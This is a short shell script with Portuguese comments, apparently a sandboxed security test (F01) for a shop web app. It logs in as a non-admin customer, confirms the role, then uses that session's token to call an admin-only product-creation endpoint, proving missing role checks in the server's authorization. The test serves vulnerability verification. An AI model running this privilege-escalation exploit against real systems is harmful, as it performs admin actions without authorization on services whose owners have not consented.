#!/bin/sh
# F01 — [F] Sessão: login (E001) -> whoami (E006) -> POST /api/Products (E004)
# Prova que a sessão de uma persona NAO-admin (customer) executa o passo
# admin-only E004 (ACCESS.md: deny guest/authenticated/customer, allow admin).
# isAuthorized() (lib/insecurity.ts:26, server.ts:29) so valida a assinatura do
# JWT; createProduct (routes/products.ts:16-18) nao checa role.
set -eu

BASE="${SANDBOX_BASE_URL:?SANDBOX_BASE_URL ausente}"
: "${PERSONA_CUSTOMER_A_LOGIN:?PERSONA_CUSTOMER_A_LOGIN ausente}"
: "${PERSONA_CUSTOMER_A_PASSWORD:?PERSONA_CUSTOMER_A_PASSWORD ausente}"

# --- E001: login como customer (nao-admin) --------------------------------
login_body=$(jq -nc --arg e "$PERSONA_CUSTOMER_A_LOGIN" --arg p "$PERSONA_CUSTOMER_A_PASSWORD" \
  '{email:$e,password:$p}')
echo "== E001 POST /rest/user/login (persona customer) =="
login_resp=$(curl -sS -X POST "$BASE/rest/user/login" \
  -H 'Content-Type: application/json' --data "$login_body")
echo "$login_resp"
token=$(printf '%s' "$login_resp" | jq -r '.authentication.token // empty')
if [ -z "$token" ]; then
  echo "PREP FAIL: login nao retornou token" >&2
  exit 2
fi

# --- E006: whoami confirma que a sessao e de um NAO-admin ------------------
echo "== E006 GET /rest/user/whoami (cookie token) =="
whoami_resp=$(curl -sS "$BASE/rest/user/whoami" --cookie "token=$token")
echo "$whoami_resp"
role=$(printf '%s' "$whoami_resp" | jq -r '.user.role // empty')
if [ -z "$role" ]; then
  echo "PREP FAIL: whoami nao resolveu a sessao" >&2
  exit 2
fi
if [ "$role" = "admin" ]; then
  echo "PREP FAIL: persona resolvida como admin; nao prova passo cross-persona" >&2
  exit 2
fi

# --- E004: passo admin-only executado com a sessao do customer ------------
echo "== E004 POST /api/Products (Bearer da sessao customer) =="
status=$(curl -sS -o /tmp/f01_body -w '%{http_code}' -X POST "$BASE/api/Products" \
  -H "Authorization: Bearer $token" \
  -H 'Content-Type: application/json' \
  --data '{"name":"poc-f01","description":"criado por sessao nao-admin","price":1}')
echo "status=$status"
cat /tmp/f01_body; echo

if [ "$status" = "201" ]; then
  echo "VULN: sessao role=$role (nao-admin) criou produto em E004 (admin-only no ACCESS.md)"
  exit 0
fi

echo "defesa resistiu: E004 negou a sessao nao-admin (status=$status)"
exit 3
